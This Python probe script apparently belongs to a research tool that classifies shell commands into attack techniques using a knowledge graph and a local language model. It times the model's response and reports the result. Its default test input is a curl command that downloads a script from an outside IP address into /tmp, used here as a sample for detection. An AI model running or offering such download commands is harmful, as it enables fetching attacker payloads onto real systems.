"""Task 3.3 probe — one real call to the running Bonsai server.

Proves the end-to-end neuro-symbolic path against the actual model, and MEASURES it.
The server runs at roughly 4 tok/s on the 8 GiB card, so the default 16384-token budget
would take ~1 hour; this probe therefore uses a bounded budget (``--max-tokens``) and
reports what actually happened rather than assuming it worked.

The model reasons before answering and that reasoning counts against the output budget
(see docs/design/slm_runtime.md), so a small budget can legitimately return empty content.
If that happens the probe says so instead of pretending the integration failed.

Usage:
    python scripts/28_slm_probe.py [--max-tokens N] [--command "..."]
"""

from __future__ import annotations

import csv
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from gnsr.common.paths import PROCESSED_DIR  # noqa: E402
from gnsr.granular.behavior_table import CONDITION_ATTRS, to_decision_row  # noqa: E402
from gnsr.reasoning.granular_engine import (  # noqa: E402
    KnowledgeGraphView,
    ReferenceIndex,
    classify,
)
from gnsr.reasoning.log_parser import Observation  # noqa: E402
from gnsr.reasoning.reasoner import LlamaServerReasoner  # noqa: E402

TABLE = PROCESSED_DIR / "behavior_table.csv"
DEFAULT_COMMAND = "curl -s http://198.51.100.9/p.sh -o /tmp/p.sh"


def _rows(path: Path) -> list[dict]:
    with path.open(encoding="utf-8") as fh:
        return list(csv.DictReader(fh))


def main() -> int:
    args = sys.argv[1:]
    max_tokens = 512
    timeout = 900
    command = DEFAULT_COMMAND
    no_think = "--no-think" in args
    if "--max-tokens" in args:
        max_tokens = int(args[args.index("--max-tokens") + 1])
    if "--timeout" in args:
        timeout = int(args[args.index("--timeout") + 1])
    if "--command" in args:
        command = args[args.index("--command") + 1]

    table = _rows(TABLE)
    ref = ReferenceIndex.build([r for r in table if r.get("split") == "train"],
                               CONDITION_ATTRS, "technique_id")
    kg = KnowledgeGraphView.load(PROCESSED_DIR)

    obs = Observation(session_id="probe", index=0, command=command)
    vec = obs.attributes()
    vec["command"] = command
    verdict = classify(vec, ref, kg)
    candidates = verdict.upper[:8]
    names = {t: kg.name(t) for t in candidates}

    print(f"[probe] command   : {command}")
    print(f"[probe] granular  : {verdict.verdict} mu={float(verdict.confidence):.3f} "
          f"support={verdict.support} candidates={len(verdict.upper)}")
    print(f"[probe] sending   : {candidates}")

    extra = {"chat_template_kwargs": {"enable_thinking": False}} if no_think else None
    llm = LlamaServerReasoner(max_tokens=max_tokens, timeout=timeout, extra_body=extra)
    if not llm.is_available():
        print("[probe] server not listening -- nothing to do")
        return 2

    print(f"[probe] max_tokens: {max_tokens}  timeout {timeout}s  "
          f"thinking={'off' if no_think else 'on'}  "
          f"(at ~4 tok/s, 16384 tokens would take ~1h)")

    t0 = time.perf_counter()
    try:
        proposals = llm.propose(command, candidates, {"technique_names": names})
    except Exception as exc:                                  # noqa: BLE001
        print(f"[probe] REQUEST FAILED after {time.perf_counter() - t0:.1f}s: "
              f"{type(exc).__name__}: {exc}")
        return 1
    dt = time.perf_counter() - t0

    print(f"[probe] elapsed   : {dt:.1f}s")
    print(f"[probe] parsed    : {[(p.technique_id, round(p.confidence, 3)) for p in proposals]}")
    ranked = [p for p in proposals if p.confidence > 0]
    if ranked:
        print(f"[probe] SLM ranked: {[(p.technique_id, p.name) for p in ranked[:3]]}")
        print("[probe] RESULT: model returned usable JSON over the granular candidate set")
        return 0
    print("[probe] RESULT: no ranked output -- budget too small for this model's "
          "reasoning-before-answer behaviour (see docs/design/slm_runtime.md)")
    return 3


if __name__ == "__main__":
    raise SystemExit(main())
